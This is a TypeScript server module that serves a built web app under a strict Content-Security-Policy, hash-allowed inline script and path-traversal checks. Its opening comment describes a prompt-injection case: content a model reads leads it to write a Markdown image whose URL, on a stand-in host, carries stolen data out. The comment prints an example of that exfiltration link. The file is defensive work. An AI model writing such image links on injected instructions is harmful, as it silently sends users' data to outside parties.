/**
 * Serving the built page, and saying what it is allowed to do.
 *
 * The page renders text a model wrote, and a model can be talked into writing
 * anything: a page it read, a file in a repository or a synced message can all
 * carry instructions. The renderer already refuses raw HTML, so a script cannot
 * get in that way. What it could not stop was an image —
 * `![](https://elsewhere.example/?q=<whatever the model was told to put here>)`
 * is valid Markdown, and the browser requesting it is the leak. No click, no
 * script, nothing on screen.
 *
 * So the page is served with a Content-Security-Policy, which is the browser
 * enforcing what this file states: scripts, styles, fonts and connections come
 * from this origin and nowhere else, and images from this origin or from data
 * the page already holds (which is how a generated image arrives). A remote
 * image in a reply simply does not load.
 *
 * In development the page comes from Vite, not from here, and has no policy —
 * its hot-reload client needs inline script. The policy is a property of the
 * built app, which is the one people run.
 */

import { hash } from "node:crypto";
import { readFile } from "node:fs/promises";
import { extname, join, normalize, sep } from "node:path";

const MIME: Record<string, string> = {
  ".html": "text/html; charset=utf-8",
  ".js": "text/javascript; charset=utf-8",
  ".css": "text/css; charset=utf-8",
  ".json": "application/json; charset=utf-8",
  ".woff2": "font/woff2",
  ".svg": "image/svg+xml",
  ".png": "image/png",
  ".ico": "image/x-icon",
};

/** An inline `<script>` — one with a body and no `src`. */
const INLINE_SCRIPT = /<script(?![^>]*\bsrc=)[^>]*>([\s\S]*?)<\/script>/gi;

/**
 * The policy for one `index.html`.
 *
 * The page has exactly one inline script: the few lines that set the theme
 * before first paint, inline so a dark-theme user never sees a white flash. It
 * is allowed by its hash rather than by `'unsafe-inline'`, so it and nothing
 * else may run — and the hash is taken from the file as built, so editing that
 * script cannot leave a stale one behind.
 *
 * `style-src` does allow inline, because React writes `style` attributes and
 * the components use them throughout. A style cannot run code or, with
 * `img-src` and `font-src` as they are, fetch from another origin.
 */
export function contentSecurityPolicy(indexHtml: string): string {
  const scripts = [...indexHtml.matchAll(INLINE_SCRIPT)].map(
    (match) => `'sha256-${hash("sha256", match[1] ?? "", "base64")}'`,
  );

  return [
    "default-src 'self'",
    `script-src ${["'self'", ...scripts].join(" ")}`,
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: blob:",
    "font-src 'self' data:",
    "connect-src 'self'",
    "object-src 'none'",
    "base-uri 'none'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ].join("; ");
}

/**
 * A function that answers a path with a file from `root`.
 *
 * Anything that is not a file in the bundle is `index.html`, so the app owns
 * its own routing. Paths are resolved and checked to stay inside the bundle —
 * this listens on a socket, so a `..` in a request must not be able to read
 * the filesystem.
 */
export function createPageServer(root: string): (pathname: string) => Promise<Response> {
  const index = join(root, "index.html");
  let policy: string | null = null;

  /** Read once: the bundle does not change while the process runs. */
  async function headers(type: string): Promise<Record<string, string>> {
    policy ??= contentSecurityPolicy(await readFile(index, "utf8"));
    return {
      "content-type": type,
      "content-security-policy": policy,
      // A file is what its Content-Type says, never what its bytes resemble.
      "x-content-type-options": "nosniff",
      // Nothing here links out by design, but a model's reply can — and the
      // address of a local app is nobody else's business.
      "referrer-policy": "no-referrer",
      // The legacy spelling of `frame-ancestors`, for browsers that read only it.
      "x-frame-options": "DENY",
    };
  }

  function resolve(pathname: string): string {
    let decoded: string;
    try {
      decoded = decodeURIComponent(pathname === "/" ? "/index.html" : pathname);
    } catch {
      // `%E0%A4%A` and its kind: not a path anyone meant, so not a file.
      return index;
    }

    const candidate = normalize(join(root, decoded));
    return candidate.startsWith(root + sep) ? candidate : index;
  }

  return async (pathname) => {
    const target = resolve(pathname);

    try {
      const body = await readFile(target);
      const type = MIME[extname(target)] ?? "application/octet-stream";
      return new Response(new Uint8Array(body), { headers: await headers(type) });
    } catch {
      // An unknown path is a client route, not a 404.
      try {
        const fallback = await readFile(index);
        return new Response(new Uint8Array(fallback), { headers: await headers(MIME[".html"]!) });
      } catch {
        return new Response("ModelDock was not built. Run: npm run build", { status: 500 });
      }
    }
  };
}
